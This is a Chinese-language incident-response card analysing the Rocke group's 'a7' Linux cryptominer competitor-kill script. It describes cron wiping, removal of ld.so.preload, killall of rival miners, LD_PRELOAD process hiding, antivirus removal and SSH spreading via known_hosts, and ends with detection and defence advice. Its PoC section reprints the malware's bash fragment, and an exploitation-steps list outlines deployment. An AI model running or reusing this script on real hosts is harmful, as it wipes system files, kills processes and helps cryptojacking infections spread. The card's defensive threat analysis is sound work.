---
id: defense-incident-response-linux-miner-competitor-kill-a7-script-ld-preload-known-hosts
title: Linux 挖矿木马竞品查杀与自保脚本（a7 类）：killall -9 竞品矿工 + chmod -x 竞品样本 + 清空含 redis 的 cron + 移走竞品 /etc/ld.so.preload + LD_PRELOAD(libprocesshider) 隐藏自身 x7 + known_hosts SSH 横向 + 卸载国产杀软
type: scenario
domain: defense
path: defense/incident-response
technique: linux-miner-competitor-kill-a7-ld-preload-libprocesshider-ssh-hosts
tags:
- incident-response
- linux
- mining
- competition-kill
- anti-forensics
- ld-preload
- process-hiding
- cron
- ssh
- ttps
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1434
  verified_at: '2026-12-20T18:12:51+08:00'
  notes: 已对照原文与图 03 核对：/tmp/.a7 锁与 clean()、清空含 redis 的 cron、mv /etc/ld.so.preload /etc/ld.so.pre、chmod -x 竞品路径、killall -9 名单与 pkill -f stratum/nativesvc/cryptonight/minerd 均与截图逐行一致；libprocesshider+LD_PRELOAD 隐藏 x7、卸载国产杀软、tar.gz、known_hosts SSH 横向与译文一致（译文未给代码，卡内已注明）；未运行样本
url: /docs/defense/incident-response/defense-incident-response-linux-miner-competitor-kill-a7-script-ld-preload-known-hosts/
draft: false
kb_aliases:
- a7 脚本
- 挖矿竞品查杀
- killall xmr-stak geth minerd
- 清空含 redis 的 cron
- libprocesshider 隐藏 x7
- known_hosts SSH 传播
- 挖矿木马互杀
---

## 一句话结论

Rocke 的 a7 是一个“清理竞品 + 自保”的 shell 脚本：用 `/tmp/.a7` 加锁防重入；遍历 `/var/spool/cron/*`、`/var/spool/cron/crontabs/*`、`/etc/*crontab`、`/etc/cron.d/*` 把含 `redis` 字样的定时任务清空（抹掉竞品靠 Redis 写入的持久化）；把竞品的 `/etc/ld.so.preload` 移走（→ `/etc/ld.so.pre`）；对竞品样本路径 `chmod -x`；用 `killall -9`/`pkill -f` 杀掉 xmr-stak、geth、gpg-agent、kworker、minerd、stratum、nativesvc、cryptonight 等进程；从 GitHub 取 libprocesshider 用 LD_PRELOAD 隐藏自身（x7）；还会检测卸载国产杀软，并按 known_hosts 尝试 SSH 横向。

## 原理

- **为什么要竞品查杀**：Linux 挖矿木马常共享弱口令/漏洞入口，先到者要独占算力；a7 类脚本杀掉同行、清掉同行的持久化与 rootkit，也降低被同行“互杀”的风险。
- **防重入**：`if [ -f /tmp/.a7 ]; then exit 101; fi; touch /tmp/.a7`，正常结束时 `clean(){ rm -f /tmp/.a7; }` 删除锁。
- **清竞品 cron**：`for f in /var/spool/cron/* /var/spool/cron/crontabs/* /etc/*crontab /etc/cron.d/*; do if grep -i -q redis "$f"; then echo > "$f"; fi; done` —— 含 redis 字样的定时任务（如经 Redis 未授权写入的 cron）被 `echo >` 清空。
- **移走竞品 preload rootkit**：`if [ -f /etc/ld.so.preload ]; then mv -f /etc/ld.so.preload /etc/ld.so.pre; fi` —— 卸掉其它家族用 ld.so.preload 挂的 hook 库（移而不删，可逆）。
- **失能竞品样本**：`chmod -x /etc/xig`、`/root/cranberry`、`/tmp/cranberry`、`/root/yam`、`/root/root.sh`、`/usr/bin/gpg-agentd`、`/usr/bin/kworker`、`/usr/local/bin/gpg-agentd` 等。
- **杀进程**：`killall -9 xig cranberry root.sh gpg-agentd gpg-agent xmr-stak kworker .gpg priscan netfs geth …`，并以 `pkill -f stratum`、`pkill -f nativesvc`、`pkill -f cryptonight`、`pkill -f minerd` 按命令行关键字杀。
- **隐藏自身**：从 GitHub 下载 libprocesshider，用 LD_PRELOAD 预加载隐藏名为 `x7` 的文件/进程（LD_PRELOAD 劫持 readdir 等，见关联卡）。
- **卸杀软与载荷**：检测并卸载多种国产反病毒软件（原文概述）；从 blog[.]sydwzl[.]cn 下载并解压 tar.gz。
- **横向**：原文称（该脚本）会从 `known_hosts` 中找 IP 地址并尝试 SSH 连接执行——译文表述为“在从 HFS 下载 a7 之前，该脚本会从 known_hosts 中寻找 IP 地址并尝试通过 SSH 连接并执行”，未给具体代码。
- **识别点**：`/tmp/.a7` 锁文件、脚本里成串的竞品进程名/路径。

## 触发条件

- 目标为已被入侵的 Linux 主机（通常 root 权限），攻击者下发并运行 a7 脚本。
- 主机上存在竞品矿工、竞品 cron 或 `/etc/ld.so.preload`。
- 可访问外网（GitHub、HFS、tar.gz 源）；SSH 可免密到 known_hosts 中的其它主机时可横向。

## 利用步骤

1. 将 a7 投放到目标并执行（或经 HFS 下载后执行）。
2. 加锁 `/tmp/.a7`，依次清含 redis 的 cron、移 ld.so.preload、chmod -x 竞品样本、killall/pkill 竞品进程。
3. 下载 libprocesshider 隐藏自身（x7）；按需卸载杀软、下载 tar.gz。
4. 读取 known_hosts 尝试 SSH 到其它主机继续执行，扩大感染。

## PoC

原文截图（图 03）中的 a7 片段：

```bash
#!/bin/bash
if [ -f /tmp/.a7 ]; then exit 101; fi
touch /tmp/.a7
function clean(){ rm -f /tmp/.a7; }
for f in /var/spool/cron/* /var/spool/cron/crontabs/* /etc/*crontab /etc/cron.d/*; do
  if grep -i -q redis "$f"; then echo > "$f"; fi
done
if [ -f /etc/ld.so.preload ]; then mv -f /etc/ld.so.preload /etc/ld.so.pre; fi
chmod -x /etc/xig
chmod -x /root/cranberry /tmp/cranberry /root/yam
chmod -x /root/root.sh
chmod -x /usr/bin/gpg-agentd
chmod -x /usr/bin/kworker
chmod -x /usr/local/bin/gpg-agentd
killall -9 xig
killall -9 cranberry
killall -9 root.sh
killall -9 gpg-agentd
killall -9 gpg-agent
killall -9 xmr-stak
killall -9 kworker
killall -9 .gpg
killall -9 priscan
killall -9 netfs
killall -9 geth
pkill -f stratum
pkill -f nativesvc
pkill -f cryptonight
pkill -f minerd
```

（后续内容原文未截全，含 LD_PRELOAD 隐藏、卸载杀软、tar.gz 下载与 SSH 部分。）

## 变体与关联

- 同团伙主卡：[[defense-incident-response-rocke-miner-git-hfs-cron-bashf-bashg-termhost-ttps]]。
- 竞品查杀同类：[[defense-incident-response-linux-miner-kswapd0-configrc-perl-authorized-keys]]（init0 竞品清理脚本）、[[defense-incident-response-teamtnt-cloud-miner-docker-2375-ttps]]（杀云厂商安全 agent）。
- 隐藏与 preload：[[pentest-persistence-ld-preload-readdir-file-hiding]]、[[pentest-persistence-linux-ld-so-preload-global]]、[[pentest-c2-k4spreader-v2-firewall-ldpreload-evasion]]（清空 /etc/ld.so.preload）。
- 挖矿 TTP 速查：[[defense-incident-response-linux-httpdns-miner-readdir-rootkit-ttps]]。

## 检测与防御

- **检测**：`/tmp/.a7`；cron 文件被清空（尤其只剩含 redis 的条目变空）；`/etc/ld.so.pre` 出现或 ld.so.preload 消失；批量 `killall -9` 竞品进程名；libprocesshider 相关下载/文件；SSH 日志出现本机主动连接 known_hosts 中主机的记录。
- **防御**：SSH 禁用 root 口令、限制 known_hosts 主机互信；文件完整性监控 `/etc/ld.so.preload` 与 cron 目录；EDR 对批量杀进程与 `pkill -f` 告警；及时修补 Java 中间件漏洞防止初始入侵。
